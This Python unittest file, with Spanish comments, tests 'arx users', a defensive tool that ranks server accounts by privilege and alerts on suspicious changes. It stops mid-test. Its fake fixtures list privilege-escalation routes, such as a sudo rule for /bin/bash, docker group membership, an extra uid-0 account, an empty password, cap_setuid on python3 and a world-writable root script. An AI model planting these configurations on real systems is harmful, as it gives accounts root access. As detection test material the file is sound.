"""0.1.3 · F1: `arx users`, el inventario de cuentas con su nivel de peligro (0-4), el camino que lo da y las señales de
sospecha; el aviso del guardián ante una cuenta nueva de nivel 3-4; y `arx users explain` (IA o plantilla).

Todo sobre un árbol de pruebas (passwd, shadow, group, sudoers, polkit, sshd, llaves, crontab, linger): nada lanza
procesos ni mira el sistema que corre la suite. Lo que en el sistema sale de `sudo -l`, del journal o de /proc se da
hecho.
Corre con:  python3 scripts/run_tests.py
"""
import os

os.environ["ARX_LANG"] = "es"

import base64  # noqa: E402
import hashlib  # noqa: E402
import json  # noqa: E402
import shutil  # noqa: E402
import stat  # noqa: E402
import struct  # noqa: E402
import sys  # noqa: E402
import tempfile  # noqa: E402
import time  # noqa: E402
import unittest  # noqa: E402
from unittest import mock  # noqa: E402

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from arx import archivekeys  # noqa: E402
from arx.modules import selfprotect, users  # noqa: E402

NOW = 1_800_000_000.0
DEB = "04B54C3CDCA79751B16BC6B5225629DF75B188BD"   # Debian Archive Automatic Signing Key (13/trixie), de archivekeys
ME, MYGID = os.getuid(), os.getgid()


def key_line(seed: bytes, comment: str = "k", options: str = "") -> tuple[str, str]:
    """Una llave pública ed25519 bien formada (de mentira) y su huella SHA256."""
    blob = b"\x00\x00\x00\x0bssh-ed25519" + b"\x00\x00\x00\x20" + hashlib.sha256(seed).digest()
    fp = "SHA256:" + base64.b64encode(hashlib.sha256(blob).digest()).decode().rstrip("=")
    line = f"ssh-ed25519 {base64.b64encode(blob).decode()} {comment}"
    return (f"{options} {line}" if options else line), fp


SUDO = {
    "admin1": "User admin1 may run the following commands on host:\n    (ALL : ALL) ALL\n",
    "ops": "User ops may run the following commands on host:\n    (root) NOPASSWD: /usr/bin/apt, /usr/bin/apt-get\n",
    "svc": "User svc may run the following commands on host:\n    (root) /usr/bin/systemctl restart nginx\n",
    "vimmer": "User vimmer may run the following commands on host:\n    (root) /bin/bash\n",
    "pgonly": "User pgonly may run the following commands on host:\n    (postgres) ALL\n",
}


# lo que execcaps diría del programa en un Debian (su página de manual): systemctl y apt paginan
FAKE_CAPS = {"systemctl": {"pager", "pagersecure"}, "apt": {"pager"}, "apt-get": {"pager"}}


def hermetic_admins(test):
    """admins.grant_is_root con su lógica de verdad, sin mirar el disco de quien corre la suite."""
    from arx.modules import admins, execcaps
    test.real_distro = archivekeys.host_distro
    for patch in (mock.patch.object(admins, "_others_can_write", lambda path: False),
                  mock.patch.object(execcaps, "caps", lambda path, name=None: set(FAKE_CAPS.get(name, ()))),
                  mock.patch.object(execcaps, "systemd_version", lambda: None),
                  mock.patch.object(archivekeys, "host_distro", lambda root="": "debian")):
        patch.start()
        test.addCleanup(patch.stop)


class Tree(unittest.TestCase):
    """Un servidor de mentira con una cuenta de cada nivel."""

    def setUp(self):
        hermetic_admins(self)
        self.d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.d, True)
        old = {k: os.environ.get(k) for k in ("ARX_STATE_DIR", "ARX_CONFIG_DIR")}
        os.environ["ARX_STATE_DIR"] = os.path.join(self.d, "state")
        os.environ["ARX_CONFIG_DIR"] = os.path.join(self.d, "cfg")
        self.addCleanup(lambda: [os.environ.__setitem__(k, v) if v is not None else os.environ.pop(k, None)
                                 for k, v in old.items()])
        self.root = os.path.join(self.d, "root")
        self.asked = []
        self.passwd = [
            ("root", 0, 0, "/root", "/bin/bash"), ("toor", 0, 0, "/home/toor", "/bin/bash"),
            ("daemon", 1, 1, "/usr/sbin", "/usr/sbin/nologin"), ("www-data", 33, 33, "/var/www", "/usr/sbin/nologin"),
            ("deploy", 1001, 1001, "/home/deploy", "/bin/bash"), ("ops", 1002, 1002, "/home/ops", "/bin/bash"),
            ("admin1", 1003, 1003, "/home/admin1", "/bin/bash"), ("alice", 1004, 1004, "/home/alice", "/bin/bash"),
            ("bob", 1005, 1005, "/home/bob", "/bin/bash"), ("git", 1006, 1006, "/home/git", "/usr/bin/git-shell"),
            ("logger", 1007, 1007, "/home/logger", "/bin/bash"), ("svc", 1008, 1008, "/home/svc", "/bin/bash"),
            ("cronny", 1009, 1009, "/home/cronny", "/usr/sbin/nologin"), ("locked", 1010, 1010, "/home/locked", "/bin/bash"),
            ("vimmer", 1011, 1011, "/home/vimmer", "/bin/bash"), ("nopass", 1012, 1012, "/home/nopass", "/bin/bash"),
            ("pkuser", 1013, 1013, "/home/pkuser", "/bin/bash"), ("pgonly", 1014, 1014, "/home/pgonly", "/bin/bash"),
            ("lingerer", 1015, 1015, "/home/lingerer", "/bin/bash"),
        ]
        self.write("etc/passwd", "".join(f"{n}:x:{u}:{g}::{h}:{s}\n" for n, u, g, h, s in self.passwd))
        shadow = {"root": "!", "toor": "$6$x$y", "deploy": "!", "ops": "$6$x$y", "admin1": "$6$x$y", "alice": "$6$x$y",
                  "bob": "!", "git": "$6$x$y", "logger": "$6$x$y", "svc": "$6$x$y", "locked": "!*", "vimmer": "$6$x$y",
                  "nopass": "", "pkuser": "!", "pgonly": "$6$x$y", "lingerer": "!", "daemon": "*", "www-data": "*",
                  "cronny": "!"}
        self.shadow = shadow
        self.write("etc/shadow", "".join(f"{n}:{h}:20000:0:99999:7:::\n" for n, h in shadow.items()), 0o600)
        self.write("etc/group", "root:x:0:\nsudo:x:27:admin1\nadm:x:4:logger\ndocker:x:999:deploy\n"
                                "kvm:x:998:\n" + "".join(f"{n}:x:{g}:\n" for n, _u, g, _h, _s in self.passwd if g > 0))
        self.write("etc/sudoers", "Defaults env_reset\n%sudo ALL=(ALL:ALL) ALL\nops ALL=(root) NOPASSWD: /usr/bin/apt\n"
                                  "svc ALL=(root) /usr/bin/systemctl restart nginx\n#1011 ALL=(root) /bin/bash\n"
                                  "pgonly ALL=(postgres) ALL\n#includedir /etc/sudoers.d\n", 0o440)
        self.write("etc/ssh/sshd_config", "PasswordAuthentication yes\nPermitRootLogin prohibit-password\n")
        self.bob_key, self.bob_fp = key_line(b"bob")
        self.write("home/bob/.ssh/authorized_keys", self.bob_key + "\n")
        self.toor_key, _fp = key_line(b"toor", options='command="/usr/bin/backup"')
        self.write("home/git/.ssh/authorized_keys", key_line(b"git")[0] + "\n")
        self.write("var/spool/cron/crontabs/cronny", "* * * * * /usr/bin/true\n")
        self.write("var/lib/systemd/linger/lingerer", "")
        self.write("usr/lib/polkit-1/polkitd", "")
        self.write("etc/polkit-1/rules.d/50-pk.rules",
                   'polkit.addRule(function(action, subject) {\n'
                   '  if (action.id == "org.freedesktop.packagekit.package-install" && subject.user == "pkuser") {\n'
                   '    return polkit.Result.YES;\n  }\n});\n')
        # lo que cualquiera puede leer y nadie escribir (el árbol es de quien corre la suite)
        for rel in ("etc", "etc/sudoers.d"):
            os.makedirs(os.path.join(self.root, rel), exist_ok=True)

    def write(self, rel, text, mode=0o644):
        path = os.path.join(self.root, rel)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as f:
            f.write(text)
        os.chmod(path, mode)
        os.utime(path, (NOW - 30 * 86400, NOW - 30 * 86400))
        return path

    def sudo(self, name):
        self.asked.append(name)
        return SUDO.get(name)

    def ctx(self, **over):
        given = dict(sudo=self.sudo, logins={}, procs={}, ports={}, suid=[], caps={}, webroots=[], base={},
                     known={}, sensitive=[], units=[{"unit": "nginx.service", "user": "www-data",
                                                    "code": ["/usr/sbin/nginx"]}])
        given.update(over)
        return users.context(**{"root": self.root, "now": NOW, **given})

    def inv(self, **over):
        return {a["name"]: a for a in users.inventory(self.ctx(**over), note=False)}


class Levels(Tree):
    def test_each_level_with_the_path_that_gives_it(self):
        inv = self.inv()
        expect = {
            "root": (4, "uid0"), "toor": (4, "uid0"), "deploy": (4, "group_docker"), "admin1": (4, "sudo_all"),
            "vimmer": (4, "sudo_shell"), "ops": (4, "sudo_packages"), "svc": (3, "sudo_command"),
            "logger": (3, "group_adm"), "pkuser": (3, "polkit_packages"), "alice": (2, "login_password"),
            "bob": (2, "login_key"), "cronny": (2, "crontab"), "lingerer": (2, "linger"), "nopass": (2, "login_empty"),
            "pgonly": (2, "login_password"), "git": (1, "login_restricted"), "www-data": (1, "service"),
            "daemon": (0, None), "locked": (0, None),
        }
        for name, (level, code) in expect.items():
            a = inv[name]
            self.assertEqual(a["level"], level, (name, a["paths"]))
            if code:
                self.assertEqual(a["paths"][0]["code"], code, name)
            self.assertEqual(a["level_name"], users.level_name(level))
            self.assertEqual(a["phrase"], users.tr(users.LEVEL_PHRASES[level]))

    def test_the_phrases_are_the_design_ones(self):
        self.assertEqual(users.tr(users.LEVEL_PHRASES[4]), "Puede hacer cualquier cosa en el servidor, como el "
                                                         "administrador.")
        self.assertEqual([users.level_name(lv) for lv in users.LEVELS],
                         ["Crítico", "Alto", "Medio", "Bajo", "Sin acceso"])

    def test_the_way_it_gets_there_is_said_plainly(self):
        inv = self.inv()
        self.assertIn("docker", inv["deploy"]["because"])
        self.assertIn("(grupo sudo)", inv["admin1"]["because"])
        self.assertIn("/usr/bin/apt", inv["ops"]["because"])
        self.assertIn("sin contraseña", inv["ops"]["because"])   # NOPASSWD se hereda en la lista
        self.assertIn("que permite actuar como administrador", inv["ops"]["because"])
        self.assertIn("/usr/bin/systemctl restart nginx", inv["svc"]["because"])   # acotada: Alto
        self.assertEqual(len(inv["ops"]["sudo"]), 2)
        self.assertTrue(all(g["nopasswd"] for g in inv["ops"]["sudo"]))
        self.assertEqual([g["as_users"] for g in inv["pgonly"]["sudo"]], [["postgres"]])
        self.assertEqual(inv["pgonly"]["level"], 2)               # como postgres, que no existe aquí: nada más
        self.assertIn("no puede entrar", inv["daemon"]["because"])
        card = users.card(inv["deploy"])
        self.assertTrue(card[0].startswith("deploy · Crítico — «Puede hacer cualquier cosa en el servidor, como el "
                                           "administrador», porque está en el grupo docker"), card[0])

    def test_sudo_is_asked_only_for_who_the_rules_can_name(self):
        self.inv()
        self.assertEqual(sorted(set(self.asked)), ["admin1", "ops", "pgonly", "svc", "vimmer"])

    def test_a_directory_of_rules_asks_everybody(self):
        self.write("etc/nsswitch.conf", "sudoers: files sss\n")
        self.inv()
        self.assertIn("alice", self.asked)

    def test_the_most_dangerous_first_and_the_suspicious_before_the_quiet(self):
        inv = users.inventory(self.ctx(), note=False)
        levels = [a["level"] for a in inv]
        self.assertEqual(levels, sorted(levels, reverse=True))
        order = [a["name"] for a in inv]
        self.assertLess(order.index("toor"), order.index("root"))   # mismo nivel: la que tiene más señales antes

    def test_a_locked_account_in_a_powerful_group_is_still_critical(self):
        inv = self.inv()
        self.assertEqual(inv["deploy"]["access"]["password"], "locked")
        self.assertEqual(inv["deploy"]["level"], 4)
        self.assertIn("contraseña bloqueada", users.card(inv["deploy"])[1])

    def test_an_expired_account_cannot_log_in(self):
        self.write("etc/shadow", "alice:$6$x$y:20000:0:99999:7::1:\n", 0o600)
        self.assertEqual(self.inv()["alice"]["level"], 0)

    def test_ssh_that_does_not_let_it_in_does_not_count_its_keys(self):
        self.write("etc/ssh/sshd_config", "AllowUsers alice\n")
        bob = self.inv()["bob"]
        self.assertEqual(bob["level"], 0)
        self.assertFalse(bob["access"]["ssh_allowed"])

    def test_a_forced_command_key_is_low(self):
        self.write("home/bob/.ssh/authorized_keys", self.toor_key + "\n")
        bob = self.inv()["bob"]
        self.assertEqual((bob["level"], bob["paths"][0]["code"]), (1, "login_forced"))

    def test_doas_and_polkit_admin(self):
        self.write("etc/doas.conf", "permit nopass alice as root\n")
        self.write("etc/polkit-1/rules.d/40-admin.rules",
                   'polkit.addAdminRule(function(action, subject) { return ["unix-group:kvm", "unix-user:bob"]; });\n')
        inv = self.inv()
        self.assertEqual((inv["alice"]["level"], inv["alice"]["paths"][0]["code"]), (4, "doas_root"))
        self.assertEqual((inv["bob"]["level"], inv["bob"]["paths"][0]["code"]), (4, "polkit_admin"))

    def test_a_polkit_rule_for_other_tasks_gives_no_level(self):
        """Lab Debian 13: systemd-networkd.rules deja a systemd-network poner el nombre o la hora; no es un nivel."""
        self.write("usr/share/polkit-1/rules.d/systemd-networkd.rules",
                   'polkit.addRule(function(action, subject) {\n  if (action.id == "org.freedesktop.hostname1.set-hostname"'
                   ' && subject.user == "alice") { return polkit.Result.YES; }\n});\n')
        alice = self.inv()["alice"]
        self.assertEqual((alice["level"], alice["paths"][0]["code"]), (2, "login_password"))
        self.assertNotIn("polkit", json.dumps(alice["paths"]))

    def test_a_shared_uid_runs_as_the_first_account(self):
        inv = self.inv(procs={0: ["sshd", "cron"]}, ports={0: ["tcp 22 (all)"]})
        self.assertEqual(inv["root"]["activity"]["ports"], ["tcp 22 (all)"])
        self.assertEqual(inv["toor"]["activity"], {"processes": 0, "programs": [], "ports": []})

    def test_without_polkitd_the_rules_do_not_count(self):
        os.remove(os.path.join(self.root, "usr/lib/polkit-1/polkitd"))
        self.assertEqual(self.inv()["pkuser"]["level"], 0)

    def test_no_secret_is_kept(self):
        inv = users.inventory(self.ctx(), note=False)
        text = json.dumps(inv)
        self.assertNotIn("$6$", text)
        self.assertNotIn(self.bob_key.split()[1], text)   # la llave nunca; la huella sí
        self.assertIn(self.bob_fp, text)


class HostWidePaths(Tree):
    """Lo que da poder a cualquiera que pueda actuar: escribir donde el sistema confía, set-uid y capacidades."""

    def add_writer(self):
        """Una cuenta con el uid de quien corre la suite: es la dueña de todo el árbol."""
        me = ("writer", ME, MYGID, "/home/writer", "/bin/bash")
        self.write("etc/passwd", "".join(f"{n}:x:{u}:{g}::{h}:{s}\n" for n, u, g, h, s in [*self.passwd, me]))
        shadow = {**self.shadow, "writer": "$6$x$y"}
        self.write("etc/shadow", "".join(f"{n}:{h}:20000:0:99999:7:::\n" for n, h in shadow.items()), 0o600)

    def test_writing_sudoers_d_is_critical(self):
        sens = users.sensitive_entries(self.root)
        self.assertIn("/etc/sudoers.d", [p for p, _ in sens])
        self.add_writer()
        inv = self.inv(sensitive=sens)
        w = inv["writer"]
        self.assertEqual(w["level"], 4)
        self.assertIn("write_sensitive_dir", [p["code"] for p in w["paths"]])
        self.assertEqual(inv["alice"]["level"], 2)   # los ficheros son de quien corre la suite, no de alice

    def test_an_unpackaged_setuid_and_a_root_capability(self):
        prog = self.write("usr/local/bin/x", "", 0o4755)
        py = self.write("usr/bin/python3", "", 0o755)
        inv = self.inv(suid=[("/usr/local/bin/x", os.lstat(prog), None)], caps={"/usr/bin/python3": "cap_setuid"})
        codes = [p["code"] for p in inv["alice"]["paths"]]
        self.assertEqual(inv["alice"]["level"], 4)
        self.assertIn("suid_unpackaged", codes)
        self.assertIn("caps_root", codes)
        self.assertEqual(inv["daemon"]["level"], 0)   # quien no puede actuar no gana nada por ellos
        os.chmod(py, 0o700)
        inv = self.inv(caps={"/usr/bin/python3": "cap_setuid"})
        self.assertEqual(inv["alice"]["level"], 2)    # no puede ejecutarlo

    def test_the_installed_setuid_is_named_before_its_copies(self):
        st = os.lstat(self.write("usr/local/bin/x", "", 0o4755))
        inv = self.inv(suid=[("/tmp/x", st, None), ("/var/tmp/x", st, None), ("/usr/local/bin/x", st, None)])
        paths = [p["evidence"]["paths"] for p in inv["alice"]["paths"] if p["code"] == "suid_unpackaged"]
        self.assertEqual(paths, [["/usr/local/bin/x"], ["/tmp/x"], ["/var/tmp/x"]])

    def test_a_dangerous_capability_on_a_plain_program_is_high(self):
        self.write("usr/bin/tool", "", 0o755)
        inv = self.inv(caps={"/usr/bin/tool": "cap_dac_read_search,cap_net_raw"})
        self.assertEqual((inv["alice"]["level"], inv["alice"]["paths"][0]["code"]), (3, "caps_dangerous"))

    def test_the_code_of_a_service(self):
        self.add_writer()
        self.write("opt/app/run.py", "", 0o755)
        root_unit = [{"unit": "app.service", "user": None, "code": ["/usr/bin/python3", "/opt/app/run.py"]}]
        w = self.inv(units=root_unit)["writer"]
        self.assertEqual((w["level"], w["paths"][0]["code"]), (4, "service_root_code"))
        app_unit = [{"unit": "app.service", "user": "app", "code": ["/opt/app/run.py"]}]
        w = self.inv(units=app_unit)["writer"]
        self.assertEqual((w["level"], w["paths"][0]["code"]), (3, "service_code"))
        w = self.inv(webroots=["/opt/app"])["writer"]
        self.assertIn("web_code", [p["code"] for p in w["paths"]])

    def test_a_link_is_not_writable_because_lstat_says_0777(self):
        """Lab Debian 13: /bin → usr/bin; lstat de un enlace da 0777 y cualquier cuenta «podía cambiar /bin/true»."""
        self.write("usr/bin/true", "", 0o755)
        os.symlink("usr/bin", os.path.join(self.root, "bin"))
        unit = [{"unit": "apparmor.service", "user": None, "code": ["/bin/true"]}]
        alice = self.inv(units=unit)["alice"]
        self.assertEqual(alice["level"], 2, alice["paths"])
        self.add_writer()
        self.assertIn("service_root_code", [p["code"] for p in self.inv(units=unit)["writer"]["paths"]])

    def test_units_and_their_code_are_read_from_the_tree(self):
        self.write("etc/systemd/system/app.service", "[Service]\nUser=app\nExecStart=/usr/bin/python3 /opt/app/run.py\n"
                                                     "ExecStartPre=-/opt/app/pre.sh\n")
        os.makedirs(os.path.join(self.root, "etc/systemd/system/multi-user.target.wants"), exist_ok=True)
        os.symlink("/etc/systemd/system/app.service",
                   os.path.join(self.root, "etc/systemd/system/multi-user.target.wants/app.service"))
        got = users.units(self.root)
        self.assertEqual(got, [{"unit": "app.service", "user": "app",
                                "code": ["/usr/bin/python3", "/opt/app/run.py", "/opt/app/pre.sh"]}])


class Signals(Tree):
    def codes(self, a):
        return [s["code"] for s in a["signals"]]

    def test_uid0_that_is_not_root_and_a_shared_uid(self):
        inv = self.inv()
        self.assertIn("uid0_other", self.codes(inv["toor"]))
        self.assertIn("uid_shared", self.codes(inv["toor"]))
        self.assertIn("uid_shared", self.codes(inv["root"]))
        self.assertNotIn("uid0_other", self.codes(inv["root"]))

    def test_empty_password_and_password_without_second_factor(self):
        inv = self.inv()
        self.assertIn("empty_password", self.codes(inv["nopass"]))
        self.assertIn("password_no_2fa", self.codes(inv["admin1"]))     # nivel 4, contraseña, SSH con contraseña
        self.assertNotIn("password_no_2fa", self.codes(inv["alice"]))   # nivel 2: no es la señal
        self.write("etc/pam.d/sshd", "auth required pam_google_authenticator.so\n")
        self.write("etc/ssh/sshd_config", "PasswordAuthentication no\nKbdInteractiveAuthentication yes\n")
        self.assertNotIn("password_no_2fa", self.codes(self.inv()["admin1"]))

    def test_a_recent_key_and_one_added_after_sealing(self):
        path = os.path.join(self.root, "home/bob/.ssh/authorized_keys")
        os.utime(path, (NOW - 3 * 86400, NOW - 3 * 86400))
        _other, other_fp = key_line(b"other")
        base = {"meta": {"sealed": True},
                "integrity_files": {"/home/bob/.ssh/authorized_keys": {"ok": True, "g": "authorized_keys_users",
                                                                       "canon": [["key", "ssh-ed25519", other_fp, ""]]}}}
        bob = self.inv(base=base)["bob"]
        self.assertIn("keys_before", self.codes(bob))
        self.assertIn("key_after_seal", self.codes(bob))
        self.assertIn("hace 3 día(s)", next(s["text"] for s in bob["signals"] if s["code"] == "keys_before"))

    def test_what_counts_is_what_the_keys_file_says_not_its_date(self):
        path = os.path.join(self.root, "home/bob/.ssh/authorized_keys")
        host = os.path.join(self.root, "etc/ssh/ssh_host_ed25519_key")
        with open(path, encoding="utf-8") as f:
            text = f.read()

        def at(days, file=path):
            os.utime(file, (NOW - days * 86400,) * 2)

        def look(entry):
            known = {"seeded_at": "2026-01-01T00:00:00Z", "accounts": {"bob": {"uid": 1005, "initial": True, **entry}}}
            ctx = self.ctx(known=known)
            bob = {a["name"]: a for a in users.inventory(ctx, note=False)}["bob"]
            said = {"keys_recent", "keys_before"} & set(self.codes(bob))
            return said, users._keys_state(bob, known["accounts"]["bob"], ctx)

        at(3)
        recent, keys = look({})
        self.assertEqual(recent, {"keys_before"})                       # ya estaba y es reciente: se dice
        self.assertEqual(look({"keys": keys}), ({"keys_before"}, keys))
        self.assertEqual(look({"initial": False})[0], {"keys_recent"})  # una cuenta creada con Arx aquí
        keys = {f: {**k, "at": NOW - 30 * 86400} for f, k in keys.items()}
        self.assertEqual(look({"keys": keys}), (set(), keys))           # se reescribió igual (un agente de la nube)
        with open(path, "a", encoding="utf-8") as f:
            f.write(key_line(b"another")[0] + "\n")
        at(300)
        recent, now = look({"keys": keys})
        self.assertEqual(recent, {"keys_recent"})                       # cambió, diga lo que diga su fecha
        self.assertEqual([(k["at"], "before" in k) for k in now.values()], [(NOW, False)])
        with open(path, "w", encoding="utf-8") as f:
            f.write(text)
        with open(host, "w", encoding="utf-8") as f:
            f.write("x")
        at(1), at(1, host)
        self.assertFalse(look({})[0])                                   # la llave con la que se creó el servidor
        at(0.5)
        self.assertTrue(look({})[0])
        at(300)
        self.assertEqual(look({"keys": {}})[0], {"keys_recent"})        # Arx ya había mirado y ese fichero no estaba
        os.rename(path, path + ".x")
        self.assertEqual(look({"keys": keys}), (set(), keys))           # falta un rato y vuelve igual: no cambió nada

    def test_new_account_outside_a_window_and_inside_one(self):
        known = {"seeded_at": "2026-01-01T00:00:00Z",
                 "accounts": {"alice": {"uid": 1004, "first_seen": "2026-12-01T10:00:00Z", "initial": False},
                              "bob": {"uid": 1005, "first_seen": "2026-12-01T10:00:00Z", "initial": False,
                                      "window": {"by": "ana"}},
                              "ops": {"uid": 1002, "first_seen": "2026-01-01T00:00:00Z", "initial": True}}}
        inv = self.inv(known=known)
        alice = next(s for s in inv["alice"]["signals"] if s["code"] == "new_account")
        self.assertIn("fuera de cualquier ventana de una cuenta de Arx", alice["text"])
        bob = next(s for s in inv["bob"]["signals"] if s["code"] == "new_account")
        self.assertIn("durante la pausa de mantenimiento que abrió ana", bob["text"])
        self.assertNotIn("new_account", self.codes(inv["ops"]))
        sealed = {**known, "sealed_at": "2026-12-10T00:00:00Z", "sealed": {"alice": {"power_groups": []},
                                                                           "deploy": {"power_groups": []}}}
        inv = self.inv(known=sealed)
        self.assertNotIn("new_account", self.codes(inv["alice"]))   # estaba al sellar: es de la línea base
        self.assertIn("new_account", self.codes(inv["ops"]))        # no estaba al sellar
        self.assertIn("después de sellar la línea base", next(s["text"] for s in inv["ops"]["signals"]
                                                               if s["code"] == "new_account"))
        self.assertIn("group_new", self.codes(inv["deploy"]))       # docker no lo tenía al sellar

    def test_dormant_then_active_and_a_network_it_never_used(self):
        logins = {"alice": [{"t": NOW - 120 * 86400, "origin": "198.51.100.7", "method": "password",
                             "fingerprint": None},
                            {"t": NOW - 2 * 86400, "origin": "203.0.113.9", "method": "password", "fingerprint": None}]}
        base = {"sets": {"login_users": {"alice@198.51.100.7": 1}}}
        alice = self.inv(logins=logins, base=base)["alice"]
        self.assertIn("dormant", self.codes(alice))
        self.assertIn("new_origin", self.codes(alice))
        self.assertEqual(alice["logins"]["last_origin"], "203.0.113.9")
        same_net = {"alice": [{"t": NOW - 2 * 86400, "origin": "198.51.100.200", "method": "publickey",
                               "fingerprint": "SHA256:x"}]}
        self.assertNotIn("new_origin", self.codes(self.inv(logins=same_net, base=base)["alice"]))

    def test_related_to_a_finding_of_the_report(self):
        alice = self.inv(related={"alice": ["un minero corre como alice"]})["alice"]
        self.assertIn("related", self.codes(alice))


class Known(Tree):
    def test_the_first_time_every_account_is_initial_then_new_ones_are_noted(self):
        accs = users.read_passwd(self.root)
        k = users.note_seen(accs, NOW, window=lambda: None)
        self.assertTrue(all(e["initial"] for e in k["accounts"].values()))
        k = users.note_seen([*accs, {"name": "eve", "uid": 1100}], NOW + 60, window=lambda: {"by": "ana"})
        self.assertFalse(k["accounts"]["eve"]["initial"])
        self.assertEqual(k["accounts"]["eve"]["window"], {"by": "ana"})
        k = users.note_seen(accs, NOW + 120, window=lambda: None)
        self.assertNotIn("eve", k["accounts"])   # se fue: si vuelve, es nueva otra vez

    def test_the_sealed_snapshot(self):
        inv = users.inventory(self.ctx(), note=False)
        users.seal_snapshot(inv, NOW)
        k = users.load_known()
        self.assertEqual(k["sealed"]["deploy"]["power_groups"], ["docker"])
        self.assertEqual(k["sealed"]["bob"]["keys"], [self.bob_fp])


class GuardAlert(Tree):
    """§9-5 (decisión de Mauricio): el guardián avisa de cada cuenta nueva, de cualquier nivel (4 crítico, 3 alto,
    2 medio, 0-1 informativo), y de cada cambio de nivel de una cuenta que ya existía, con las rutas de todo el
    servidor; dentro de una pausa, el porqué nombra quién la abrió y la gravedad no baja."""

    def setUp(self):
        super().setUp()
        self.root = os.path.realpath(self.root)   # /var/folders → /private/var/folders (macOS): el código se resuelve
        users._acct.clear()
        users._acct.update(users._ACCT0)
        self.addCleanup(lambda: (users._acct.clear(), users._acct.update(users._ACCT0)))
        self.calls = 0
        self.window = None
        self.units = [{"unit": "nginx.service", "user": "www-data", "code": ["/usr/sbin/nginx"]}]
        self.over = {}

    def factory(self):
        self.calls += 1
        return self.ctx(known=users.load_known(), units=self.units, **self.over)

    def run_guard(self, sig, now=NOW):
        with mock.patch.object(users, "_signature", lambda root="": sig), \
                mock.patch.object(users, "_window", lambda: self.window):
            return users.account_findings(ctx_factory=self.factory, now=now)

    def accounts(self, extra=(), group=None):
        """Reescribe passwd, shadow y group con las cuentas de partida y `extra` (nombre, uid, shell, hash)."""
        rows = [*self.passwd, *((n, u, u, f"/home/{n}", sh) for n, u, sh, _h in extra)]
        self.write("etc/passwd", "".join(f"{n}:x:{u}:{g}::{h}:{s}\n" for n, u, g, h, s in rows))
        shadow = {**self.shadow, **{n: h for n, _u, _sh, h in extra}}
        self.write("etc/shadow", "".join(f"{n}:{h}:20000:0:99999:7:::\n" for n, h in shadow.items()), 0o600)
        group = group or {"sudo": "admin1", "adm": "logger", "docker": "deploy"}
        self.write("etc/group", f"root:x:0:\nsudo:x:27:{group['sudo']}\nadm:x:4:{group['adm']}\n"
                                f"docker:x:999:{group['docker']}\nkvm:x:998:\n"
                                + "".join(f"{n}:x:{g}:\n" for n, _u, g, _h, _s in rows if g > 0))

    def by_user(self, out):
        return {f["target"]["user"]: f for f in out}

    def test_each_new_account_alerts_once_with_the_severity_of_its_level(self):
        self.assertEqual(self.run_guard(("a",)), [])          # la primera vez: las de partida, sin aviso
        self.assertEqual(self.run_guard(("a",)), [])          # nada cambió: ni se recalcula
        self.assertEqual(self.calls, 1)
        self.accounts([("intruder", 1200, "/bin/bash", "$6$x$y"), ("auditor", 1201, "/bin/bash", "$6$x$y"),
                       ("plain", 1202, "/bin/bash", "$6$x$y"), ("robot", 1203, "/usr/sbin/nologin", "!")],
                      {"sudo": "admin1", "adm": "logger,auditor", "docker": "deploy,intruder"})
        got = self.by_user(self.run_guard(("b",)))
        self.assertEqual({u: (f["sev"], f["kind"], f["target"]["level"]) for u, f in got.items()},
                         {"intruder": ("crit", "account_new_powerful", 4), "auditor": ("high", "account_new_powerful", 3),
                          "plain": ("med", "account_new", 2), "robot": ("info", "account_new", 0)})
        self.assertIn("docker", got["intruder"]["detail"])
        self.assertIn("si no la creaste tú", got["plain"]["why"])
        self.assertTrue(got["intruder"]["fp_key"].startswith("account_new_powerful|intruder|1200"))
        self.assertEqual(self.run_guard(("c",)), [])          # una vez cada una
        from arx import kinds
        self.assertTrue(all(kinds.known(k) for k in ("account_new_powerful", "account_new", "account_level_changed")))

    def test_a_program_running_for_a_moment_is_not_a_change_of_level(self):
        """_apt mientras corre apt: Sin acceso → Bajo → Sin acceso, sin aviso. Un servicio suyo sí lo cambia."""
        self.accounts([("quiet", 105, "/usr/sbin/nologin", "!")])
        self.run_guard(("a",))
        self.over = {"procs": {105: ["http", "https"]}}
        self.assertEqual(self.run_guard(("b",)), [])
        self.over = {}
        self.assertEqual(self.run_guard(("c",)), [])
        self.units = [*self.units, {"unit": "x.service", "user": "quiet", "code": []}]
        got = self.by_user(self.run_guard(("d",)))
        self.assertEqual({u: (f["target"]["previous"], f["target"]["level"]) for u, f in got.items()}, {"quiet": (0, 1)})

    def test_a_level_change_up_and_down_says_both_levels_and_what_changed_it(self):
        self.run_guard(("a",))
        self.accounts(group={"sudo": "admin1,alice", "adm": "logger", "docker": "deploy"})
        SUDO["alice"] = SUDO["admin1"]
        self.addCleanup(SUDO.pop, "alice", None)
        got = self.by_user(self.run_guard(("b",)))
        self.assertEqual(list(got), ["alice"])
        up = got["alice"]
        self.assertEqual((up["sev"], up["kind"]), ("crit", "account_level_changed"))
        self.assertEqual((up["target"]["previous"], up["target"]["level"]), (2, 4))
        self.assertIn("pasó de Medio a Crítico", up["detail"])
        self.assertIn("(grupo sudo)", up["detail"])
        self.assertIn("sin que nadie lo anunciara", up["why"])
        self.accounts(group={"sudo": "", "adm": "logger", "docker": "deploy"})
        SUDO.pop("alice")
        got = self.by_user(self.run_guard(("c",)))
        self.assertEqual(sorted(got), ["admin1", "alice"])
        down = got["admin1"]
        self.assertEqual((down["sev"], down["target"]["previous"], down["target"]["level"]), ("info", 4, 2))
        self.assertIn("pasó de Crítico a Medio", down["detail"])
        self.assertIn("ya no tiene lo que le daba el nivel Crítico", down["detail"])
        self.assertIn("(grupo sudo)", down["detail"])          # lo que tenía antes
        self.assertEqual(down["why"], "la cuenta puede hacer menos que antes")
        self.assertNotEqual(up["fp_key"], got["alice"]["fp_key"])   # cada cambio, su aviso
        k = users.load_known()
        self.assertEqual((k["accounts"]["alice"]["level"], k["accounts"]["admin1"]["level"]), (2, 2))

    def test_a_root_script_made_writable_is_seen_with_no_account_change(self):
        """El recálculo con las rutas de todo el servidor: un chmod de un script que root ejecuta sube a quien puede
        escribirlo, sin que cambie ninguna cuenta (lo vigilado del último recálculo)."""
        script = self.write("opt/job/run.sh", "#!/bin/sh\n", 0o755)
        self.units = [*self.units, {"unit": "job.service", "user": None, "code": ["/opt/job/run.sh"]}]
        self.run_guard(("a",))
        self.assertEqual(self.run_guard(("a",)), [])
        os.chmod(script, 0o777)
        got = self.by_user(self.run_guard(("a",)))
        self.assertIn("alice", got)
        f = got["alice"]
